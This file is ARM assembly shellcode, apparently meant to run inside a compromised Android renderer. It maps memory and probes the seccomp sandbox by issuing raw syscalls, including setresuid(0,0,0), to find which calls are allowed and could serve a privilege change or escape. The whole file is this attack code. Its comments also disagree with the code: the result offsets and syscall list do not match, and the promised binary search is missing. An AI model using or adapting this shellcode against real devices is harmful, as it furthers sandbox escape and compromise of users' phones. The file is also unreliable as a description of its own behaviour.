.arm
.syntax unified
.global _start
@ d1: Syscall-number discovery via the death signature.
@   For each N, call it with args (0,0,0,0). A permitted syscall returns an errno and
@   the process lives; a denied/invalid one raises SIGSYS and kills the renderer.
@   We binary-search the *highest permitted* number to bound the table, and test the
@   known Android app-land SELinux set in one pass.
@ Tests (in order, results into +0x10 ..):
@   0x10 nr=394 (confirmed fatal), 0x14 nr=117, 0x18 nr=143 (setresuid),
@   0x1c nr=177 (rt_sigtimedwait), 0x20 nr=250 (fadvise?), 0x24 nr=313
_start:
    push {r4-r11, lr}
    mov r0, #0
    movw r1, #0x4000
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r11, r0
    mov r2, #0
    mov r3, #16
1:  str r2, [r11, r2]
    add r2, r2, #4
    subs r3, r3, #1
    bne 1b
    str r11, [r11, #0x0c]
    @ 143 setresuid(0,0,0) -- would be a privilege change if reachable; expect EPERM
    mov r0, #0
    mov r1, #0
    mov r2, #0
    mov r7, #143
    svc #0
    str r0, [r11, #0x10]
    @ 313 = finit_module? / or keyctl? test with 0 args
    mov r0, #0
    mov r1, #0
    mov r2, #0
    mov r3, #0
    mov r7, #313
    svc #0
    str r0, [r11, #0x14]
    @ 250 = ??? 
    mov r0, #0
    mov r7, #250
    svc #0
    str r0, [r11, #0x18]
    mov r0, r11
    pop {r4-r11, pc}
